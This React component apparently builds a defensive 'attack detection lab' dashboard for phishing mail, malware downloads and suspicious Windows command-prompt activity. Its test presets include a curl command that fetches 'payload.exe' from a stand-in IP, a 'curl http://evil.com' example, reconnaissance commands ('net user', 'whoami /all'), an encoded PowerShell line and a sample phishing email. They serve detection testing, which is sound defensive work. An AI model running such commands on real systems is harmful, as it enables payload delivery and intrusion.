import React, { useState, useEffect, useRef } from 'react';
import {
  MailWarning,
  FileWarning,
  Terminal,
  ShieldAlert,
  ShieldCheck,
  Volume2,
  Upload,
  Globe,
  AlertTriangle,
  Search,
  RefreshCw,
  Bug,
  Zap
} from 'lucide-react';
import {
  scanPhishing,
  scanMalwareFile,
  scanMalwareUrl,
  scanCommand,
  fetchCommandHistory,
  fetchDownloadsWatch,
  fetchMailWatch,
  linkImapMail
} from '../services/api';
import { audioAlert } from '../utils/audioAlert';

export default function ThreatLabTab({ soundEnabled = true, onAlertCreated }) {
  // 1. Phishing & Fake Mail State
  const [sender, setSender] = useState('security@paypa1-verify-login.xyz');
  const [subject, setSubject] = useState('URGENT: Your Bank Account Has Been Suspended!');
  const [body, setBody] = useState('Dear user, verify your account and password immediately or your funds will be locked. Click here to update payment.');
  const [phishingUrl, setPhishingUrl] = useState('http://198.51.100.77/login/verify?otp=required');
  const [phishingResult, setPhishingResult] = useState(null);
  const [isScanningPhishing, setIsScanningPhishing] = useState(false);
  const [showImapLink, setShowImapLink] = useState(false);
  const [imapHost, setImapHost] = useState('imap.gmail.com');
  const [imapUser, setImapUser] = useState('');
  const [imapPass, setImapPass] = useState('');
  const [mailWatchState, setMailWatchState] = useState({ linked: false, events: [], error: null });
  const lastMailKeyRef = useRef(null);

  // 2. Malware & Download Scanner State
  const [selectedFile, setSelectedFile] = useState(null);
  const [downloadUrl, setDownloadUrl] = useState('http://198.51.100.44/drop/invoice_update.pdf.exe');
  const [malwareResult, setMalwareResult] = useState(null);
  const [isScanningMalware, setIsScanningMalware] = useState(false);
  const [downloadEvents, setDownloadEvents] = useState([]);
  const [watchDir, setWatchDir] = useState('Downloads');
  const lastDownloadKeyRef = useRef(null);

  // 3. Unauthorized Command Prompt Monitor State
  const [cmdInput, setCmdInput] = useState('curl http://198.51.100.44/payload.exe -o update.exe');
  const [cmdEvents, setCmdEvents] = useState([]);
  const [cmdResult, setCmdResult] = useState(null);
  const [isScanningCmd, setIsScanningCmd] = useState(false);
  const lastCmdKeyRef = useRef(null);

  const playBeepIfEnabled = (shouldBeep) => {
    if (shouldBeep && soundEnabled) {
      audioAlert.playThreatSiren();
    }
  };

  // Poll Live Command Prompt, Auto-Defender Downloads Watch, and Linked IMAP Mail every 2.5s
  useEffect(() => {
    let active = true;
    const pollAllWatchers = async () => {
      try {
        const [cmdData, dlData, mailData] = await Promise.all([
          fetchCommandHistory(),
          fetchDownloadsWatch(),
          fetchMailWatch()
        ]);
        if (!active) return;

        // 1. Live CMD Watch
        const cEvents = cmdData?.events || [];
        setCmdEvents(cEvents);
        if (cEvents.length > 0) {
          const newest = cEvents[0];
          const key = `${newest.command}-${newest.detected_at}`;
          if (lastCmdKeyRef.current !== null && key !== lastCmdKeyRef.current && newest.trigger_beep) {
            playBeepIfEnabled(true);
            if (onAlertCreated) onAlertCreated();
          }
          lastCmdKeyRef.current = key;
        }

        // 2. Real-Time Windows Defender Downloads Watch
        if (dlData?.watch_dir) setWatchDir(dlData.watch_dir);
        const dEvents = dlData?.events || [];
        setDownloadEvents(dEvents);
        if (dEvents.length > 0) {
          const newestDl = dEvents[0];
          const dlKey = `${newestDl.filename}-${newestDl.scanned_at}`;
          if (lastDownloadKeyRef.current !== null && dlKey !== lastDownloadKeyRef.current && newestDl.trigger_beep) {
            playBeepIfEnabled(true);
            if (onAlertCreated) onAlertCreated();
          }
          lastDownloadKeyRef.current = dlKey;
        }

        // 3. Linked IMAP Mail Watch
        if (mailData) {
          setMailWatchState(mailData);
          const mEvents = mailData.events || [];
          if (mEvents.length > 0) {
            const newestMail = mEvents[0];
            const mKey = `${newestMail.subject}-${newestMail.scanned_at}`;
            if (lastMailKeyRef.current !== null && mKey !== lastMailKeyRef.current && newestMail.trigger_beep) {
              playBeepIfEnabled(true);
              if (onAlertCreated) onAlertCreated();
            }
            lastMailKeyRef.current = mKey;
          }
        }
      } catch (err) {
        // Silent poll error
      }
    };
    pollAllWatchers();
    const timer = setInterval(pollAllWatchers, 2500);
    return () => {
      active = false;
      clearInterval(timer);
    };
  }, [soundEnabled]);

  const handleScanPhishing = async (e) => {
    e?.preventDefault();
    setIsScanningPhishing(true);
    try {
      const res = await scanPhishing({ sender, subject, body, url: phishingUrl });
      setPhishingResult(res);
      playBeepIfEnabled(res.trigger_beep);
      if (res.is_spam && onAlertCreated) onAlertCreated();
    } catch (err) {
      console.error('Phishing scan error:', err);
    } finally {
      setIsScanningPhishing(false);
    }
  };

  const handleScanMalwareFile = async (testEicar = false) => {
    setIsScanningMalware(true);
    try {
      let res;
      if (testEicar || selectedFile) {
        const formData = new FormData();
        if (testEicar) {
          formData.append('test_eicar', 'true');
          formData.append('download_url', downloadUrl);
        } else {
          formData.append('file', selectedFile);
          formData.append('download_url', downloadUrl);
        }
        res = await scanMalwareFile(formData);
      } else {
        res = await scanMalwareUrl({ download_url: downloadUrl });
      }
      setMalwareResult(res);
      playBeepIfEnabled(res.trigger_beep);
      if (res.is_malicious && onAlertCreated) onAlertCreated();
    } catch (err) {
      console.error('Malware scan error:', err);
    } finally {
      setIsScanningMalware(false);
    }
  };

  const handleScanCommand = async (e) => {
    e?.preventDefault();
    if (!cmdInput.trim()) return;
    setIsScanningCmd(true);
    try {
      const res = await scanCommand({ command: cmdInput, source_process: 'cmd.exe' });
      setCmdResult(res);
      playBeepIfEnabled(res.trigger_beep);
      const hist = await fetchCommandHistory();
      setCmdEvents(hist?.events || []);
      if (res.is_harmful && onAlertCreated) onAlertCreated();
    } catch (err) {
      console.error('Command scan error:', err);
    } finally {
      setIsScanningCmd(false);
    }
  };

  return (
    <div className="space-y-6 font-mono">
      {/* Header Banner */}
      <div className="cyber-card rounded-2xl p-5 border border-cyber-border-neon bg-gradient-to-r from-cyber-black via-cyber-card to-cyber-black relative overflow-hidden shadow-neon-sm">
        <div className="absolute top-0 left-0 right-0 h-[2px] bg-gradient-to-r from-transparent via-cyber-neon to-transparent" />
        <div className="flex flex-col md:flex-row items-start md:items-center justify-between gap-4">
          <div className="flex items-center gap-3.5">
            <div className="p-3 rounded-2xl bg-rose-950/60 border border-rose-700/70 text-rose-400">
              <ShieldAlert className="w-6 h-6 animate-pulse" />
            </div>
            <div>
              <h1 className="text-base font-black text-white tracking-wider uppercase">
                ATTACK DETECTION LAB // PHISHING, MALWARE &amp; UNAUTHORIZED CMD
              </h1>
              <p className="text-[11px] text-slate-400 mt-1">
                Live detection for Fake Mail/Browser Spam, Virus/Malware Downloads, and Unauthorized Command Prompt activity with audible Beep alerts.
              </p>
            </div>
          </div>
          <button
            onClick={() => audioAlert.playThreatSiren()}
            className="flex items-center gap-2 px-3.5 py-2 rounded-xl bg-rose-950/50 hover:bg-rose-900/60 border border-rose-700/70 text-rose-300 text-xs font-bold transition"
          >
            <Volume2 className="w-4 h-4 animate-pulse" />
            Test Beep Siren
          </button>
        </div>
      </div>

      {/* 3-Column Interactive Detectors */}
      <div className="grid grid-cols-1 xl:grid-cols-3 gap-6">
        {/* 1. PHISHING & FAKE MAIL DETECTOR */}
        <div className="cyber-card rounded-2xl p-5 border border-cyber-border flex flex-col justify-between space-y-4">
          <div className="space-y-3">
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-2">
                <MailWarning className="w-5 h-5 text-amber-400" />
                <h2 className="text-sm font-bold text-white uppercase">1. Phishing &amp; Fake Mail</h2>
              </div>
              <span className="text-[10px] px-2 py-0.5 rounded bg-amber-950 text-amber-300 border border-amber-800">
                T1566 // SPAM
              </span>
            </div>

            <div className="flex gap-2">
              <button
                type="button"
                onClick={() => {
                  setSender('security@paypa1-verify-login.xyz');
                  setSubject('URGENT: Your Bank Account Has Been Suspended!');
                  setBody('Dear user, verify your account and password immediately or your funds will be locked. Click here to update payment.');
                  setPhishingUrl('http://198.51.100.77/login/verify?otp=required');
                }}
                className="flex-1 text-[10px] py-1.5 px-2 rounded-lg bg-rose-950/40 hover:bg-rose-900/50 border border-rose-800/70 text-rose-300 font-bold transition"
              >
                Load Fake Mail
              </button>
              <button
                type="button"
                onClick={() => {
                  setSender('updates@github.com');
                  setSubject('Weekly Repository Digest');
                  setBody('Here is your weekly summary of pull requests and commits in your workspace.');
                  setPhishingUrl('https://github.com/notifications');
                }}
                className="flex-1 text-[10px] py-1.5 px-2 rounded-lg bg-emerald-950/40 hover:bg-emerald-900/50 border border-emerald-800/70 text-emerald-300 font-bold transition"
              >
                Load Safe Mail
              </button>
            </div>

            <form onSubmit={handleScanPhishing} className="space-y-2.5 text-xs">
              <div>
                <label className="text-[10px] text-slate-400 block mb-1">SENDER ADDRESS</label>
                <input
                  value={sender}
                  onChange={(e) => setSender(e.target.value)}
                  className="w-full px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border text-slate-200 focus:border-cyber-neon outline-none"
                />
              </div>
              <div>
                <label className="text-[10px] text-slate-400 block mb-1">EMAIL SUBJECT</label>
                <input
                  value={subject}
                  onChange={(e) => setSubject(e.target.value)}
                  className="w-full px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border text-slate-200 focus:border-cyber-neon outline-none"
                />
              </div>
              <div>
                <label className="text-[10px] text-slate-400 block mb-1">WEB APPLI / BROWSER URL</label>
                <input
                  value={phishingUrl}
                  onChange={(e) => setPhishingUrl(e.target.value)}
                  className="w-full px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border text-slate-200 focus:border-cyber-neon outline-none"
                />
              </div>
              <div>
                <label className="text-[10px] text-slate-400 block mb-1">EMAIL BODY</label>
                <textarea
                  rows={3}
                  value={body}
                  onChange={(e) => setBody(e.target.value)}
                  className="w-full px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border text-slate-200 focus:border-cyber-neon outline-none"
                />
              </div>
              <button
                type="submit"
                disabled={isScanningPhishing}
                className="w-full py-2 rounded-xl bg-gradient-to-r from-amber-600 to-rose-600 hover:from-amber-500 hover:to-rose-500 text-white font-bold flex items-center justify-center gap-2 transition"
              >
                {isScanningPhishing ? <RefreshCw className="w-4 h-4 animate-spin" /> : <Search className="w-4 h-4" />}
                Check Spam &amp; Harm
              </button>
            </form>
          </div>

          {phishingResult && (
            <div className={`p-3.5 rounded-xl border text-xs space-y-2 ${
              phishingResult.is_spam
                ? 'bg-rose-950/40 border-rose-700 text-rose-200'
                : 'bg-emerald-950/40 border-emerald-700 text-emerald-200'
            }`}>
              <div className="flex items-center justify-between font-bold">
                <span className="flex items-center gap-1.5">
                  {phishingResult.is_spam ? <AlertTriangle className="w-4 h-4 text-rose-400" /> : <ShieldCheck className="w-4 h-4 text-emerald-400" />}
                  {phishingResult.verdict}
                </span>
                <span>{phishingResult.risk_score}/100</span>
              </div>
              <div className="text-[11px]">
                <span className="text-slate-400 font-bold">What Harm Is There: </span>
                <span>{phishingResult.what_harm}</span>
              </div>
              <ul className="text-[10px] text-slate-300 list-disc pl-4 space-y-0.5">
                {phishingResult.reasons?.slice(0, 3).map((r, i) => <li key={i}>{r}</li>)}
              </ul>
            </div>
          )}

          {/* Optional Real Inbox Link (IMAP) */}
          <div className="pt-2 border-t border-cyber-border space-y-2">
            <button
              type="button"
              onClick={() => setShowImapLink(!showImapLink)}
              className="w-full text-[10px] py-1.5 px-2.5 rounded-lg bg-cyber-black border border-cyber-border hover:border-cyber-neon text-slate-300 flex items-center justify-between transition"
            >
              <span>LINK REAL MAILBOX (GMAIL / OUTLOOK IMAP)</span>
              <span className={mailWatchState.linked ? 'text-cyber-neon font-bold' : 'text-slate-500'}>
                {mailWatchState.linked ? 'LINKED' : 'NOT LINKED'}
              </span>
            </button>

            {showImapLink && (
              <div className="p-3 rounded-xl bg-cyber-black/80 border border-cyber-border space-y-2 text-[10px]">
                <input
                  value={imapHost}
                  onChange={(e) => setImapHost(e.target.value)}
                  placeholder="IMAP Host (e.g. imap.gmail.com)"
                  className="w-full px-2.5 py-1 rounded bg-cyber-card border border-cyber-border text-slate-200 outline-none"
                />
                <input
                  value={imapUser}
                  onChange={(e) => setImapUser(e.target.value)}
                  placeholder="Email address (e.g. you@gmail.com)"
                  className="w-full px-2.5 py-1 rounded bg-cyber-card border border-cyber-border text-slate-200 outline-none"
                />
                <input
                  type="password"
                  value={imapPass}
                  onChange={(e) => setImapPass(e.target.value)}
                  placeholder="16-char App Password (not regular password)"
                  className="w-full px-2.5 py-1 rounded bg-cyber-card border border-cyber-border text-slate-200 outline-none"
                />
                <button
                  type="button"
                  onClick={async () => {
                    const res = await linkImapMail({
                      imap_host: imapHost,
                      imap_user: imapUser,
                      imap_app_password: imapPass
                    });
                    setMailWatchState(res);
                  }}
                  className="w-full py-1.5 rounded bg-cyber-neon text-cyber-black font-bold"
                >
                  Connect &amp; Auto-Scan Inbox
                </button>
                {mailWatchState.error && (
                  <p className="text-rose-400">{mailWatchState.error}</p>
                )}
              </div>
            )}

            {mailWatchState.events?.length > 0 && (
              <div className="space-y-1 max-h-28 overflow-y-auto">
                {mailWatchState.events.map((m, i) => (
                  <div key={i} className={`p-2 rounded-lg border text-[10px] ${m.is_spam ? 'bg-rose-950/30 border-rose-800 text-rose-200' : 'bg-cyber-black border-cyber-border text-slate-300'}`}>
                    <div className="font-bold flex justify-between">
                      <span className="truncate">{m.subject || 'Inbox Email'}</span>
                      <span>{m.verdict}</span>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>
        </div>

        {/* 2. MALWARE & WEB DOWNLOAD SCANNER */}
        <div className="cyber-card rounded-2xl p-5 border border-cyber-border flex flex-col justify-between space-y-4">
          <div className="space-y-3">
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-2">
                <Bug className="w-5 h-5 text-rose-400" />
                <h2 className="text-sm font-bold text-white uppercase">2. Malware &amp; Download</h2>
              </div>
              <span className="text-[10px] px-2 py-0.5 rounded bg-cyber-neon-dim text-cyber-neon border border-cyber-border-neon flex items-center gap-1">
                <span className="w-1.5 h-1.5 rounded-full bg-cyber-neon animate-ping" />
                AUTO-DEFENDER
              </span>
            </div>

            <div className="p-2.5 rounded-xl bg-cyber-black/80 border border-cyber-border text-[10px] text-slate-300 leading-relaxed">
              <span className="text-cyber-neon font-bold">WINDOWS DEFENDER MODE ACTIVE:</span> Automatically watching <code className="text-white truncate">{watchDir}</code>. Any file downloaded from Chrome/Edge is scanned automatically with a Beep!
            </div>

            <div className="flex gap-2">
              <button
                type="button"
                onClick={() => handleScanMalwareFile(true)}
                className="flex-1 text-[10px] py-1.5 px-2 rounded-lg bg-rose-950/40 hover:bg-rose-900/50 border border-rose-800/70 text-rose-300 font-bold transition"
              >
                Test EICAR Virus
              </button>
              <button
                type="button"
                onClick={async () => {
                  setSelectedFile(null);
                  setDownloadUrl('https://cdn.kernel.org/pub/linux/docs/README.txt');
                  setIsScanningMalware(true);
                  try {
                    const res = await scanMalwareUrl({ download_url: 'https://cdn.kernel.org/pub/linux/docs/README.txt', filename: 'README.txt' });
                    setMalwareResult(res);
                  } finally {
                    setIsScanningMalware(false);
                  }
                }}
                className="flex-1 text-[10px] py-1.5 px-2 rounded-lg bg-emerald-950/40 hover:bg-emerald-900/50 border border-emerald-800/70 text-emerald-300 font-bold transition"
              >
                Test Safe Download
              </button>
            </div>

            <div className="space-y-2.5 text-xs">
              <div>
                <label className="text-[10px] text-slate-400 block mb-1">WEB BROWSE / DOWNLOAD URL</label>
                <div className="flex items-center gap-2 px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border">
                  <Globe className="w-3.5 h-3.5 text-cyan-400 shrink-0" />
                  <input
                    value={downloadUrl}
                    onChange={(e) => setDownloadUrl(e.target.value)}
                    className="w-full bg-transparent text-slate-200 outline-none"
                  />
                </div>
              </div>

              <div>
                <label className="text-[10px] text-slate-400 block mb-1">OR SELECT DOWNLOADED FILE TO SCAN</label>
                <label className="flex flex-col items-center justify-center p-4 rounded-xl border-2 border-dashed border-cyber-border hover:border-cyber-neon bg-cyber-black/60 cursor-pointer transition text-center">
                  <Upload className="w-5 h-5 text-cyber-neon mb-1" />
                  <span className="text-[11px] text-slate-300">
                    {selectedFile ? `${selectedFile.name} (${selectedFile.size} bytes)` : 'Click to choose any file (.exe, .bat, .txt, .pdf...)'}
                  </span>
                  <input
                    type="file"
                    className="hidden"
                    onChange={(e) => setSelectedFile(e.target.files?.[0] || null)}
                  />
                </label>
              </div>

              <button
                type="button"
                onClick={() => handleScanMalwareFile(false)}
                disabled={isScanningMalware}
                className="w-full py-2 rounded-xl bg-gradient-to-r from-rose-700 to-rose-500 hover:from-rose-600 hover:to-rose-400 text-white font-bold flex items-center justify-center gap-2 transition"
              >
                {isScanningMalware ? <RefreshCw className="w-4 h-4 animate-spin" /> : <FileWarning className="w-4 h-4" />}
                Scan Download / File
              </button>
            </div>
          </div>

          {malwareResult && (
            <div className={`p-3.5 rounded-xl border text-xs space-y-2 ${
              malwareResult.is_malicious
                ? 'bg-rose-950/40 border-rose-700 text-rose-200'
                : 'bg-emerald-950/40 border-emerald-700 text-emerald-200'
            }`}>
              <div className="flex items-center justify-between font-bold">
                <span className="flex items-center gap-1.5">
                  {malwareResult.is_malicious ? <AlertTriangle className="w-4 h-4 text-rose-400" /> : <ShieldCheck className="w-4 h-4 text-emerald-400" />}
                  {malwareResult.verdict}
                </span>
                <span>{malwareResult.risk_score}/100</span>
              </div>
              <div className="text-[10px] text-slate-400 truncate">
                SHA256: <span className="text-slate-200">{malwareResult.sha256}</span>
              </div>
              <div className="text-[11px]">
                <span className="text-slate-400 font-bold">What Harm Is There: </span>
                <span>{malwareResult.what_harm}</span>
              </div>
              <ul className="text-[10px] text-slate-300 list-disc pl-4 space-y-0.5">
                {malwareResult.reasons?.slice(0, 3).map((r, i) => <li key={i}>{r}</li>)}
              </ul>
            </div>
          )}

          {/* Live Auto-Scanned Downloads Feed */}
          <div className="space-y-1.5">
            <div className="text-[10px] text-slate-400 font-bold uppercase">
              AUTO-SCANNED DOWNLOADS ({downloadEvents.length})
            </div>
            <div className="max-h-32 overflow-y-auto space-y-1.5 pr-1">
              {downloadEvents.length === 0 ? (
                <div className="p-2.5 rounded-xl bg-cyber-black/60 border border-cyber-border text-[10px] text-slate-500 text-center">
                  Watching Downloads folder for new files...
                </div>
              ) : (
                downloadEvents.map((ev, i) => (
                  <div
                    key={i}
                    className={`p-2 rounded-lg border text-[10px] space-y-0.5 ${
                      ev.is_malicious
                        ? 'bg-rose-950/30 border-rose-800/70 text-rose-200'
                        : 'bg-cyber-black/70 border-cyber-border text-slate-300'
                    }`}
                  >
                    <div className="flex items-center justify-between font-bold">
                      <span className="truncate text-white">{ev.filename}</span>
                      <span className={ev.is_malicious ? 'text-rose-400' : 'text-emerald-400'}>
                        {ev.is_malicious ? `MALICIOUS (${ev.risk_score})` : 'CLEAN'}
                      </span>
                    </div>
                    <div className="text-slate-400 truncate">{ev.what_harm}</div>
                  </div>
                ))
              )}
            </div>
          </div>
        </div>

        {/* 3. UNAUTHORIZED COMMAND PROMPT MONITOR */}
        <div className="cyber-card rounded-2xl p-5 border border-cyber-border flex flex-col justify-between space-y-4">
          <div className="space-y-3">
            <div className="flex items-center justify-between">
              <div className="flex items-center gap-2">
                <Terminal className="w-5 h-5 text-cyber-neon" />
                <h2 className="text-sm font-bold text-white uppercase">3. Unauthorized CMD</h2>
              </div>
              <span className="text-[10px] px-2 py-0.5 rounded bg-cyber-neon-dim text-cyber-neon border border-cyber-border-neon flex items-center gap-1">
                <span className="w-1.5 h-1.5 rounded-full bg-cyber-neon animate-ping" />
                LIVE WATCH
              </span>
            </div>

            <div className="p-2.5 rounded-xl bg-cyber-black/80 border border-cyber-border text-[10px] text-slate-300 leading-relaxed">
              <span className="text-cyber-neon font-bold">LIVE WINDOWS MONITOR:</span> Open your own <code className="text-white">cmd.exe</code> or <code className="text-white">PowerShell</code> and type a harmful command (e.g. <code className="text-rose-300">curl http://evil.com</code>, <code className="text-rose-300">net user</code>, <code className="text-rose-300">whoami /all</code>) — it is detected automatically with a Beep!
            </div>

            <form onSubmit={handleScanCommand} className="space-y-2 text-xs">
              <div className="flex gap-1.5 flex-wrap">
                {[
                  { label: 'Web C2 (curl)', val: 'curl http://198.51.100.44/payload.exe -o update.exe' },
                  { label: 'Recon (net user)', val: 'net user Administrator' },
                  { label: 'Encoded PS', val: 'powershell -enc UwB0AGEAcgB0AA==' }
                ].map((preset, idx) => (
                  <button
                    key={idx}
                    type="button"
                    onClick={() => setCmdInput(preset.val)}
                    className="text-[10px] px-2 py-1 rounded bg-cyber-card border border-cyber-border hover:border-cyber-neon text-slate-300 transition"
                  >
                    {preset.label}
                  </button>
                ))}
              </div>
              <div className="flex gap-2">
                <input
                  value={cmdInput}
                  onChange={(e) => setCmdInput(e.target.value)}
                  placeholder="Type command to test..."
                  className="flex-1 px-3 py-1.5 rounded-lg bg-cyber-black border border-cyber-border text-cyber-neon focus:border-cyber-neon outline-none"
                />
                <button
                  type="submit"
                  disabled={isScanningCmd}
                  className="px-3 py-1.5 rounded-lg bg-cyber-neon hover:bg-cyber-neon-bright text-cyber-black font-bold flex items-center gap-1 transition"
                >
                  <Zap className="w-3.5 h-3.5" />
                  Test
                </button>
              </div>
            </form>

            {cmdResult && (
              <div className={`p-3 rounded-xl border text-xs space-y-1 ${
                cmdResult.is_harmful
                  ? 'bg-rose-950/40 border-rose-700 text-rose-200'
                  : 'bg-emerald-950/40 border-emerald-700 text-emerald-200'
              }`}>
                <div className="font-bold flex justify-between">
                  <span>{cmdResult.verdict}</span>
                  <span>{cmdResult.mitre_id || 'SAFE'}</span>
                </div>
                <p className="text-[10px] text-slate-300">{cmdResult.what_harm}</p>
              </div>
            )}
          </div>

          {/* Live Observed CMD Feed */}
          <div className="space-y-1.5">
            <div className="text-[10px] text-slate-400 font-bold uppercase">
              LIVE OBSERVED PROMPT COMMANDS ({cmdEvents.length})
            </div>
            <div className="max-h-44 overflow-y-auto space-y-1.5 pr-1">
              {cmdEvents.length === 0 ? (
                <div className="p-3 rounded-xl bg-cyber-black/60 border border-cyber-border text-[11px] text-slate-500 text-center">
                  Waiting for Command Prompt / PowerShell activity...
                </div>
              ) : (
                cmdEvents.map((ev, i) => (
                  <div
                    key={i}
                    className={`p-2 rounded-lg border text-[10px] space-y-0.5 ${
                      ev.is_harmful
                        ? 'bg-rose-950/30 border-rose-800/70 text-rose-200'
                        : 'bg-cyber-black/70 border-cyber-border text-slate-300'
                    }`}
                  >
                    <div className="flex items-center justify-between font-bold">
                      <span className="text-cyber-neon">{ev.source_process}</span>
                      <span className={ev.is_harmful ? 'text-rose-400' : 'text-emerald-400'}>
                        {ev.is_harmful ? `HARM (${ev.mitre_id})` : 'NORMAL'}
                      </span>
                    </div>
                    <div className="text-white truncate">{ev.command}</div>
                  </div>
                ))
              )}
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
